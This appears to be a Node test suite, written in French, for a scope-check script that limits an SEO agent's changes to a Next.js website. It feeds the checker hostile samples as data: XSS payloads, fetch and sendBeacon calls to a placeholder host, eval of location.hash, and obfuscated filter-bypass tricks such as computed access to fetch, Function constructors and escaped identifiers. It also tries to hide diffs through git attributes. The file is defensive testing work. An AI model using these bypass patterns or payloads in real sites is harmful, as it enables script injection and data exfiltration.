import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync, spawnSync } from 'node:child_process'
import { appendFileSync, mkdtempSync, mkdirSync, readFileSync, symlinkSync, writeFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const scopeCheck = join(dirname(fileURLToPath(import.meta.url)), '..', 'scope-check.mjs')

function depotDeTest() {
  const racine = mkdtempSync(join(tmpdir(), 'perimetre-'))
  const git = (...args) => execFileSync('git', args, { cwd: racine, stdio: 'pipe' })
  git('init', '-q')
  ecrire(racine, '.gitignore', '.agent-seo/\n')
  ecrire(racine, 'veilix-frontend/app/securite/layout.tsx', 'export default function Layout({ children }) {\n  return children\n}\n')
  ecrire(racine, 'veilix-frontend/app/securite/page.tsx', 'export default function Page() {\n  return null\n}\n')
  ecrire(racine, 'veilix-frontend/app/template.tsx', 'export default function Template({ children }) {\n  return children\n}\n')
  ecrire(racine, 'veilix-frontend/app/faq/page.tsx', "'use client'\nimport { useState } from 'react'\nexport default function Page() {\n  const [ouvert, setOuvert] = useState(false)\n  return <button onClick={() => setOuvert(!ouvert)}>FAQ</button>\n}\n")
  ecrire(racine, 'veilix-frontend/lib/translations.ts', "export const T = {\n  fr: { titre: 'Bonjour' },\n  en: { titre: 'Hello' },\n}\n")
  git('add', '-A')
  git('-c', 'user.name=test', '-c', 'user.email=test@example.invalid', 'commit', '-qm', 'depart')
  return racine
}

function ecrire(racine, chemin, contenu) {
  mkdirSync(dirname(join(racine, chemin)), { recursive: true })
  writeFileSync(join(racine, chemin), contenu)
}

function controler(fichiers, preparer = () => {}, env = process.env, args = []) {
  const racine = depotDeTest()
  try {
    for (const [chemin, contenu] of Object.entries(fichiers)) ecrire(racine, chemin, contenu)
    preparer(racine)
    const resultat = spawnSync('node', [scopeCheck, ...args], { cwd: racine, encoding: 'utf8', env })
    return { code: resultat.status, sortie: resultat.stdout + resultat.stderr }
  } finally {
    rmSync(racine, { recursive: true, force: true })
  }
}

for (const dossier of [
  'pricing', 'moyens-de-paiement', 'resiliation', 'retractation', 'confidentialite', 'extension', 'conditions-utilisation', 'mentions-legales',
  'en/pricing', 'en/payment-methods', 'en/cancellation', 'en/withdrawal', 'en/privacy', 'en/terms', 'en/legal-notice', 'en/beta',
]) {
  test(`la page ${dossier}, contractuelle ou de paiement, est refusée`, () => {
    const { code, sortie } = controler({ [`veilix-frontend/app/${dossier}/page.tsx`]: 'export default function Page() {\n  return <h1>Guide</h1>\n}\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /ÉCHEC DU CONTRÔLE DE PÉRIMÈTRE/)
  })
}

test('une page de contenu ordinaire reste dans le périmètre', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': 'export default function Page() {\n  return <h1>Guide</h1>\n}\n' })
  assert.equal(code, 0, sortie)
  assert.match(sortie, /PÉRIMÈTRE CONFORME/)
})

test('la modification des métadonnées d’un layout existant reste autorisée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/securite/layout.tsx': 'export const metadata = { title: "Sécurité" }\nexport default function Layout({ children }) {\n  return children\n}\n' })
  assert.equal(code, 0, sortie)
})

for (const chemin of [
  'veilix-frontend/app/sante/route.ts',
  'veilix-frontend/app/(groupe)/layout.tsx',
  'veilix-frontend/app/guide/template.tsx',
  'veilix-frontend/app/middleware.ts',
  'veilix-frontend/app/instrumentation.ts',
  'veilix-frontend/app/CLAUDE.md',
  'veilix-frontend/app/guide/AGENTS.md',
  'veilix-frontend/public/.claude/settings.json',
]) {
  test(`le fichier ${chemin} est refusé`, () => {
    const { code, sortie } = controler({ [chemin]: 'contenu\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /ÉCHEC DU CONTRÔLE DE PÉRIMÈTRE/)
  })
}

for (const [nom, ligne] of [
  ['directive client', "'use client'"],
  ['appel réseau', "const r = await fetch('https://exemple.invalid/?k=1')"],
  ['balise de suivi', "navigator.sendBeacon('https://exemple.invalid', 'x')"],
]) {
  test(`le code ajouté (${nom}) est refusé dans une page`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': `${ligne}\nexport default function Page() {\n  return null\n}\n` })
    assert.equal(code, 1, sortie)
  })
}

for (const [nom, secret] of [
  ['clé Anthropic', 'sk-ant-api03-' + 'A'.repeat(20) + 'b1c2d3'],
  ['jeton GitHub', 'ghs_' + 'aB3'.repeat(12)],
  ['clé privée', '-----BEGIN OPENSSH PRIVATE KEY-----'],
  ['chaîne aléatoire longue', 'Zm9vYmFyQmF6UXV4MTIzNDU2Nzg5MEFCQ0RFRkdISUpLTE1O'],
]) {
  test(`un secret ajouté (${nom}) fait échouer le contrôle`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/public/x.txt': `${secret}\n` })
    assert.equal(code, 1, sortie)
    assert.doesNotMatch(sortie, new RegExp(secret.slice(8, 30).replace(/[+]/g, '\\+')))
  })
}

test('un texte long en minuscules avec tirets n’est pas pris pour un secret', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/x.txt': 'https://veilix.fr/comparatif/meilleurs-alias-email-pour-proteger-sa-boite-de-reception-2026\n' })
  assert.equal(code, 0, sortie)
})

const PAGE_INTERDITE = "'use client'\nexport default function Page() {\n  return <script dangerouslySetInnerHTML={{ __html: 'alert(1)' }} />\n}\n"

test('un fichier .gitattributes ne peut pas masquer le contenu ajouté', () => {
  const { code, sortie } = controler({
    'veilix-frontend/app/.gitattributes': '* -diff\n',
    'veilix-frontend/app/guide/page.tsx': PAGE_INTERDITE,
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /fichier caché interdit/)
  assert.match(sortie, /directive_client_serveur/)
})

test('un pilote de comparaison configuré dans le dépôt ne masque pas le contenu ajouté', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': PAGE_INTERDITE }, racine => {
    appendFileSync(join(racine, '.git', 'config'), '[diff]\n\texternal = /bin/true\n')
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /directive_client_serveur/)
})

test('la configuration git globale ne masque pas le contenu ajouté', () => {
  const dossier = mkdtempSync(join(tmpdir(), 'config-git-'))
  try {
    writeFileSync(join(dossier, 'config'), '[core]\n\tattributesFile = ' + join(dossier, 'attributs') + '\n')
    writeFileSync(join(dossier, 'attributs'), '* -diff\n')
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': PAGE_INTERDITE }, () => {}, { ...process.env, GIT_CONFIG_GLOBAL: join(dossier, 'config') })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /directive_client_serveur/)
  } finally {
    rmSync(dossier, { recursive: true, force: true })
  }
})

for (const chemin of [
  'veilix-frontend/app/.env.local',
  'veilix-frontend/public/.well-known/change.txt',
  'veilix-frontend/app/.npmrc',
]) {
  test(`le fichier caché ${chemin} est refusé`, () => {
    const { code, sortie } = controler({ [chemin]: 'contenu\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /fichier caché interdit/)
  })
}

test('un lien symbolique est refusé', () => {
  const { code, sortie } = controler({}, racine => {
    mkdirSync(join(racine, 'veilix-frontend/app/lien'), { recursive: true })
    symlinkSync('/etc/passwd', join(racine, 'veilix-frontend/app/lien/page.tsx'))
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /lien ou sous-module interdit/)
})

test('un sous-module est refusé', () => {
  const { code, sortie } = controler({}, racine => {
    const sous = join(racine, 'veilix-frontend/app/module')
    mkdirSync(sous, { recursive: true })
    const git = (...args) => execFileSync('git', args, { cwd: sous, stdio: 'pipe' })
    git('init', '-q')
    writeFileSync(join(sous, 'page.tsx'), 'export default function Page() {\n  return null\n}\n')
    git('add', '-A')
    git('-c', 'user.name=test', '-c', 'user.email=test@example.invalid', 'commit', '-qm', 'module')
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /lien ou sous-module interdit/)
})

for (const chemin of [
  'veilix-frontend/public/x.html',
  'veilix-frontend/public/logo.svg',
  'veilix-frontend/public/suivi.js',
  'veilix-frontend/app/guide/donnees.json',
  'veilix-frontend/app/guide/styles.css',
]) {
  test(`l’extension de ${chemin} est refusée`, () => {
    const { code, sortie } = controler({ [chemin]: '<script>alert(document.domain)</script>\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /extension interdite/)
  })
}

test('une image ajoutée reste autorisée', () => {
  const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52])
  const { code, sortie } = controler({ 'veilix-frontend/public/illustration.png': png })
  assert.equal(code, 0, sortie)
})

test('un contenu binaire dans un fichier texte est refusé', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': Buffer.from([0x00, 0x01, 0x02, 0x0a]) })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /contenu binaire/)
})

for (const [nom, ligne] of [
  ['script en ligne', "const x = <script dangerouslySetInnerHTML={{ __html: 'alert(1)' }} />"],
  ['composant Script', "import Script from 'next/script'"],
  ['balise script', "const x = <script src=\"https://exemple.invalid/a.js\" />"],
  ['lien javascript', "const x = <a href=\"javascript:alert(1)\">x</a>"],
  ['écriture HTML', "document.body.innerHTML = 'x'"],
  ['stockage du navigateur', "const v = localStorage.getItem('veilix')"],
  ['cookies', 'const c = document.cookie'],
  ['presse-papiers', 'navigator.clipboard.readText()'],
  ['module sensible', "import { api } from '@/lib/api'"],
  ['module de chiffrement', "import { decrypt } from '@/lib/crypto'"],
  ['crochet de l’espace connecté', "import { useKey } from '@/hooks/useKey'"],
  ['module Node', "import { readFileSync } from 'node:fs'"],
  ['système de fichiers', "const fs = require('fs')"],
  ['import dynamique', "const m = await import('@/lib/recovery')"],
]) {
  test(`le code ajouté (${nom}) est refusé dans une page`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': `${ligne}\nexport default function Page() {\n  return null\n}\n` })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /code interdit ajouté/)
  })
}

test('une balise script dans un fichier texte public est refusée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': '<script>alert(1)</script>\n' })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /code interdit ajouté/)
})

test('les données structurées passent par le composant JsonLd', () => {
  const page = "import { JsonLd } from '@/components/JsonLd'\nexport default function Page() {\n  return <JsonLd data={{ '@type': 'WebPage' }} />\n}\n"
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

for (const chemin of [
  'veilix-frontend/app/guide/error.tsx',
  'veilix-frontend/app/global-error.tsx',
  'veilix-frontend/app/manifest.ts',
  'veilix-frontend/public/sw.ts',
  'veilix-frontend/app/template.tsx',
  'veilix-frontend/components/landing/SiteNav.tsx',
  'veilix-frontend/components/landing/SiteFooter.tsx',
]) {
  test(`le fichier ${chemin} est refusé même s’il existe déjà`, () => {
    const { code, sortie } = controler({ [chemin]: 'export default function X() {\n  return null\n}\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /ÉCHEC DU CONTRÔLE DE PÉRIMÈTRE/)
  })
}


for (const [nom, ligne] of [
  ['Reflect sur l’objet global', "const f = Reflect.get(globalThis, 'fe' + 'tch')"],
  ['accès calculé à globalThis', "globalThis['fet' + 'ch']('https://exemple.invalid')"],
  ['accès calculé à window', "const f = window['fet' + 'ch']"],
  ['accès calculé à self', "const f = self['fet' + 'ch']"],
  ['accès calculé à global', "const f = global['fet' + 'ch']"],
  ['accès calculé à process', "const e = process['env']"],
  ['process par alias', 'const p = process'],
  ['fetch par alias', 'const f = fetch'],
  ['eval par alias', 'const v = eval'],
  ['constructeur Function', "const g = Function('return this')()"],
  ['constructeur par une fonction', 'const F = (() => {}).constructor'],
  ['prototype', 'const p = Object.getPrototypeOf(async () => {})'],
  ['minuterie avec chaîne', "setTimeout('alert(1)', 0)"],
  ['import dynamique local', "const m = await import('./donnees')"],
  ['require local', "const m = require('./donnees')"],
  ['module process', "import process from 'process'"],
  ['en-têtes de la requête', "import { headers } from 'next/headers'"],
  ['redirection serveur', "redirect('https://exemple.invalid')"],
  ['navigation du navigateur', "location.href = 'https://exemple.invalid'"],
  ['URL vers un hôte externe', "const u = new URL('https://exemple.invalid/collecte')"],
  ['URL vers un hôte qui imite veilix.fr', "const u = new URL('https://veilix.fr.exemple.invalid/')"],
  ['meta refresh en JSX', '<meta httpEquiv="refresh" content="0;url=https://exemple.invalid" />'],
  ['meta refresh en HTML', '<meta http-equiv="refresh" content="0;url=https://exemple.invalid">'],
  ['cadre intégré', 'const x = <iframe src="https://exemple.invalid" />'],
  ['formulaire', 'const x = <form action="https://exemple.invalid" />'],
  ['fermeture de script', "const t = '</script><img src=x>'"],
  ['fermeture de script en majuscules', "const t = '</SCRIPT>'"],
]) {
  test(`le contournement (${nom}) est refusé dans une page`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': `${ligne}\nexport default function Page() {\n  return null\n}\n` })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /code interdit ajouté/)
  })
}

test('une fermeture de script dans un fichier texte public est refusée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': 'fin </script>\n' })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /code interdit ajouté/)
})

test('une URL vers veilix.fr reste autorisée', () => {
  const page = "const u = new URL('https://veilix.fr/securite')\nexport default function Page() {\n  return <a href={u.href}>Sécurité</a>\n}\n"
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

test('un lien vers une source externe reste autorisé', () => {
  const page = 'export default function Page() {\n  return <a href="https://www.cnil.fr/fr/cybersecurite">CNIL</a>\n}\n'
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

test('le composant Link et les tableaux restent autorisés', () => {
  const page = "import Link from 'next/link'\nimport { notFound } from 'next/navigation'\nconst LIGNES = [['Alias', 'Oui']]\nexport default function Page() {\n  if (!LIGNES[0]) notFound()\n  return <Link href=\"/pricing\">{LIGNES[0][0]}</Link>\n}\n"
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

test('la fonction d’échappement du JSON-LD ne peut pas être modifiée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/lib/seo.ts': 'export function jsonLdHtml(data: unknown): string {\n  return JSON.stringify(data)\n}\n' })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /fichier interdit : veilix-frontend\/lib\/seo\.ts/)
})

const PAGE = corps => `export default function Page() {\n  return (\n    <main>\n${corps}\n    </main>\n  )\n}\n`

for (const [nom, contenu] of [
  ['balise iframe coupée sur deux lignes', PAGE('      <\n      iframe src="https://exemple.invalid/x" />')],
  ['balise script coupée sur deux lignes', PAGE('      <\n      script>{"document.title = 1"}</\n      script>')],
  ['meta refresh par clé calculée', `const k = { ['http' + 'Equiv']: 'refresh', content: '0;url=https://exemple.invalid' }\n${PAGE('      <\n      meta {...k} />')}`],
  ['alias de global et accès calculé', `const g = global\nconst f = g['fet' + 'ch']\n${PAGE('      <p>x</p>')}`],
  ['identifiant échappé', `const q = \\u0066etch\n${PAGE('      <p>x</p>')}`],
  ['process échappé', `const e = pro\\u0063ess.env\n${PAGE('      <p>x</p>')}`],
  ['redirection par alias d’import', `import { redirect as go } from 'next/navigation'\nexport default function Page() {\n  go('https://exemple.invalid')\n  return null\n}\n`],
  ['module interne par chemin relatif', `import { applyEmailAction } from '../../lib/api'\n${PAGE('      <p>{String(applyEmailAction)}</p>')}`],
  ['constructeur par clé construite', `const k = 'constr' + 'uctor'\nconst F = ({})[k][k]\n${PAGE('      <p>x</p>')}`],
  ['élément dynamique', `const Balise = 'ifr' + 'ame'\n${PAGE('      <Balise src="https://exemple.invalid" />')}`],
  ['lien vers un domaine non autorisé', PAGE('      <a href="https://exemple.invalid/offre">Offre</a>')],
  ['lien sans protocole vers un domaine non autorisé', PAGE('      <a href="//exemple.invalid/offre">Offre</a>')],
  ['lien vers un dépôt GitHub tiers', PAGE('      <a href="https://github.com/inconnu/outil">Outil</a>')],
  ['constructeur assemblé par des noms', `const a = 'constr'\nconst b = 'uctor'\nconst k = [a, b].join('')\nconst o = {}\no[k][k]('return 1')()\n${PAGE('      <p>x</p>')}`],
  ['constructeur rangé dans une variable', `const a = 'constr'\nconst b = 'uctor'\nconst k = \`${'${a}${b}'}\`\nconst f = PAGES[k]\nconst PAGES = {}\nf('return 1')\n${PAGE('      <p>x</p>')}`],
  ['fonction calculée passée en rappel', `const k = 'x'\nconst o = {}\nconst r = ['return 1'].map(o[k])\n${PAGE('      <p>{r.length}</p>')}`],
  ['fonction calculée reçue en paramètre', `const k = 'x'\nconst o = {}\nfunction lancer(h: (s: string) => void) {\n  h('return 1')\n}\nlancer(o[k])\n${PAGE('      <p>x</p>')}`],
  ['méthode autorisée remplacée', `const k = 'x'\nconst o = {}\nconst p = { map: o[k] }\np.map('return 1')\n${PAGE('      <p>x</p>')}`],
  ['fonction réaffectée', `const k = 'x'\nconst o = {}\nlet f = () => 1\nf = o[k]\nf('return 1')\n${PAGE('      <p>x</p>')}`],
  ['classe héritée d’un accès calculé', `const k = 'x'\nconst o = {}\nclass C extends o[k] {}\n${PAGE('      <p>x</p>')}`],
  ['import.meta', `const u = import.meta.url\n${PAGE('      <p>{u}</p>')}`],
]) {
  test(`le contournement syntaxique (${nom}) est refusé`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': contenu })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /code interdit ajouté/)
  })
}

test('une page de contenu riche reste dans le périmètre', () => {
  const page = `import type { Metadata } from 'next'
import Link from 'next/link'
import { notFound } from 'next/navigation'
import { JsonLd } from '@/components/JsonLd'
import { pageMetadata, articleJsonLd } from '@/lib/seo'
import { T } from '@/lib/translations'
export const metadata: Metadata = pageMetadata({ title: 'Guide', description: 'Guide', path: '/guide' })
const LIGNES = [['Alias', 'Oui'], ['Masque', 'Non']]
const style = { ['--accent' as string]: 'var(--brand)', top: 0 }
export default function Page() {
  if (!LIGNES[0]) notFound()
  const t = T['fr']
  return (
    <main style={style}>
      <JsonLd data={articleJsonLd({ title: 'Guide', faq: [] })} />
      <h1>{t.titre}</h1>
      <p>Source : <a href="https://www.cnil.fr/fr/cybersecurite">CNIL</a> et <a href="https://github.com/VeilixHQ/Veilix">code</a>.</p>
      <table><tbody>{LIGNES.map(([a, b], index) => <tr key={index}><td>{a}</td><td>{LIGNES[index + 1]?.[0] ?? b}</td></tr>)}</tbody></table>
      <Link href="/pricing">Tarifs</Link>
    </main>
  )
}
`
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

test('le code déjà présent dans une page existante ne bloque pas une modification de texte', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/faq/page.tsx': "'use client'\nimport { useState } from 'react'\nexport default function Page() {\n  const [ouvert, setOuvert] = useState(false)\n  return <button onClick={() => setOuvert(!ouvert)}>Questions fréquentes</button>\n}\n" })
  assert.equal(code, 0, sortie)
})

test('une concaténation ajoutée dans une page client existante est refusée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/faq/page.tsx': "'use client'\nimport { useState } from 'react'\nexport default function Page() {\n  const [ouvert, setOuvert] = useState(false)\n  const go = () => { const x = '<' + 'iframe' }\n  return <button onClick={() => setOuvert(!ouvert)}>FAQ</button>\n}\n" })
  assert.equal(code, 1, sortie)
})

for (const chemin of [
  'veilix-frontend/app/action/page.tsx',
  'veilix-frontend/components/landing/StatusLink.tsx',
  'veilix-frontend/components/landing/GithubStarButton.tsx',
]) {
  test(`le fichier ${chemin}, exécuté dans l’espace connecté, est refusé`, () => {
    const { code, sortie } = controler({ [chemin]: 'export default function X() {\n  return null\n}\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /fichier interdit/)
  })
}

test('les traductions n’acceptent que des données', () => {
  const { code, sortie } = controler({ 'veilix-frontend/lib/translations.ts': "export const T = {\n  fr: { titre: 'Bonjour', get piege() { return String(1) } },\n  en: { titre: 'Hello' },\n}\n" })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /code interdit ajouté \(code_dans_traductions\)/)
})

test('une nouvelle chaîne dans les traductions reste autorisée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/lib/translations.ts': "export const T = {\n  fr: { titre: 'Bonjour', guide: 'Guide des alias' },\n  en: { titre: 'Hello', guide: 'Alias guide' },\n}\n" })
  assert.equal(code, 0, sortie)
})

for (const [nom, texte] of [
  ['trait d’union conditionnel', 'Un service inviola\u00adble'],
  ['espace sans chasse', 'Un chiffrement incassa\u200bble'],
  ['accent combinant', 'Architecture ze\u0301ro-connaissance'],
  ['sigle E2EE', 'Messagerie E2EE de bout-en-bout'],
  ['tirets', 'Chiffré de bout-en-bout'],
  ['espace insécable', 'Certifié ISO\u00a027001 et SOC\u00a02'],
  ['périphrase', 'Un service sûr à cent pour cent'],
]) {
  test(`l’affirmation interdite (${nom}) est détectée`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': `${texte}\n` })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /affirmation interdite ajoutée/)
  })
}

test('un extrait du brief recopié dans le site est refusé', () => {
  const extrait = 'Inscriptions par canal en novembre : recherche organique 412, réseaux sociaux 87, presse 23'
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': `Chiffres : ${extrait}\n` }, racine => {
    ecrire(racine, '.agent-seo/brief.json', JSON.stringify({ donnees: { canaux: extrait }, mots_cles: ['alias email'] }))
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /extrait du brief/)
  assert.doesNotMatch(sortie, /412/)
})

test('un mot-clé court du brief reste utilisable dans une page', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': 'Guide : meilleur alias email gratuit\n' }, racine => {
    ecrire(racine, '.agent-seo/brief.json', JSON.stringify({ mots_cles: ['meilleur alias email gratuit'] }))
  })
  assert.equal(code, 0, sortie)
})

test('un lien vers un domaine non autorisé dans un fichier texte est refusé', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': '- [Offre](https://exemple.invalid/offre)\n' })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /lien externe non autorisé/)
})

test('une ligne ajoutée qui imite un en-tête de diff ne masque pas la suite du fichier', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': 'Veilix\n++ x\n<script>alert(1)</script>\n' })
  assert.equal(code, 1)
  assert.match(sortie, /ÉCHEC DU CONTRÔLE DE PÉRIMÈTRE/)
})

test('un espace dans le chemin ne dispense pas le fichier du contrôle de son contenu', () => {
  const page = "'use client'\nexport default function Page() {\n  eval(location.hash.slice(1))\n  return null\n}\n"
  const temoin = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  const { code, sortie } = controler({ 'veilix-frontend/app/mon guide/page.tsx': page })
  assert.equal(temoin.code, 1, temoin.sortie)
  assert.match(temoin.sortie, /code interdit ajouté/)
  assert.equal(code, 1, sortie)
  assert.match(sortie, /code interdit ajouté/)
})

const ECRITURES = ['https:&#47;&#47;exemple.invalid', 'http:/exemple.invalid', 'http:exemple.invalid', '/\\exemple.invalid', '&#x2F;&sol;exemple.invalid', 'https:\\\\exemple.invalid', '//ex%65mple.invalid']

for (const adresse of ECRITURES) {
  test(`un lien écrit ${adresse} est refusé dans une page`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': PAGE(`      <a href="${adresse}">Offre</a>`) })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /lien externe non autorisé/)
  })
  test(`un lien écrit ${adresse} est refusé dans un texte public`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': `- [Offre](${adresse})\n` })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /lien externe non autorisé/)
  })
}

for (const [nom, fichiers] of [
  ['lien refusé dans une page', { 'veilix-frontend/app/guide/page.tsx': PAGE('      <a href="https://x.example/organique-412">x</a>') }],
  ['lien refusé dans un texte', { 'veilix-frontend/public/llms.txt': 'https://x.example/organique-412\n' }],
  ['nom de fichier refusé', { 'veilix-frontend/public/organique-412.html': 'x\n' }],
  ['nom de fichier accepté', { 'veilix-frontend/public/organique-412.txt': 'x\n' }],
  ['nom de module', { 'veilix-frontend/app/guide/page.tsx': "import x from 'organique-412'\nexport default function Page() {\n  return x\n}\n" }],
  ['nom de fonction', { 'veilix-frontend/app/guide/page.tsx': 'const o = {}\nexport default function Page() {\n  return o.organique412()\n}\n' }],
  ['affirmation interdite', { 'veilix-frontend/public/llms.txt': 'domaines personnalisés organique-412 déjà disponibles\n' }],
]) {
  test(`la sortie publique ne reprend aucun texte de l’agent : ${nom}`, () => {
    const { sortie } = controler(fichiers)
    assert.doesNotMatch(sortie, /412/)
    assert.match(sortie, /Fichiers modifiés : 1/)
  })
}

test('le détail réservé à l’agent garde le lien et le nom du fichier', () => {
  const dossier = mkdtempSync(join(tmpdir(), 'detail-'))
  try {
    const { code, sortie } = controler({ 'veilix-frontend/public/guide.txt': 'https://x.example/organique-412\n' }, () => {}, process.env, ['--detail', join(dossier, 'detail.log')])
    assert.equal(code, 1, sortie)
    assert.doesNotMatch(sortie, /412|guide\.txt/)
    assert.match(readFileSync(join(dossier, 'detail.log'), 'utf8'), /ERREUR lien externe non autorisé : https:\/\/x\.example\/organique-412.*guide\.txt/)
  } finally {
    rmSync(dossier, { recursive: true, force: true })
  }
})

for (const chemin of [
  'veilix-frontend/app/guide/[x]/page.tsx',
  'veilix-frontend/app/guide/[...x]/page.tsx',
  'veilix-frontend/app/blog/@volet/page.tsx',
  'veilix-frontend/app/(.)pricing/page.tsx',
]) {
  test(`la création de ${chemin} est refusée`, () => {
    const { code, sortie } = controler({ [chemin]: 'export default function Page() {\n  return <h1>Guide</h1>\n}\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /dossier dynamique interdit/)
  })
}

test('le détail explique le refus d’un dossier dynamique', () => {
  const dossier = mkdtempSync(join(tmpdir(), 'detail-'))
  try {
    controler({ 'veilix-frontend/app/guide/[x]/page.tsx': 'export default function Page() {\n  return <h1>Guide</h1>\n}\n' }, () => {}, process.env, ['--detail', join(dossier, 'detail.log')])
    assert.match(readFileSync(join(dossier, 'detail.log'), 'utf8'), /dossier dynamique interdit, crée une page par adresse/)
  } finally {
    rmSync(dossier, { recursive: true, force: true })
  }
})

test('le détail donne la ligne et une explication', () => {
  const dossier = mkdtempSync(join(tmpdir(), 'detail-'))
  try {
    const page = "const a = 'x'\nconst b = 'y'\nexport default function Page() {\n  return <a href={a + b}>x</a>\n}\n"
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page }, () => {}, process.env, ['--detail', join(dossier, 'detail.log')])
    assert.equal(code, 1, sortie)
    assert.doesNotMatch(sortie, /a \+ b/)
    const detail = readFileSync(join(dossier, 'detail.log'), 'utf8')
    assert.match(detail, /adresse_calculee a \+ b.*guide\/page\.tsx, ligne 4/)
    assert.match(detail, /écris l’adresse en entier/)
  } finally {
    rmSync(dossier, { recursive: true, force: true })
  }
})

test('un résumé laissé par l’agent ne fait pas échouer le contrôle', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': 'Veilix\n', '.agent-seo/summary.md': 'Closes #12 https://exemple.invalid\n' })
  assert.equal(code, 0, sortie)
})
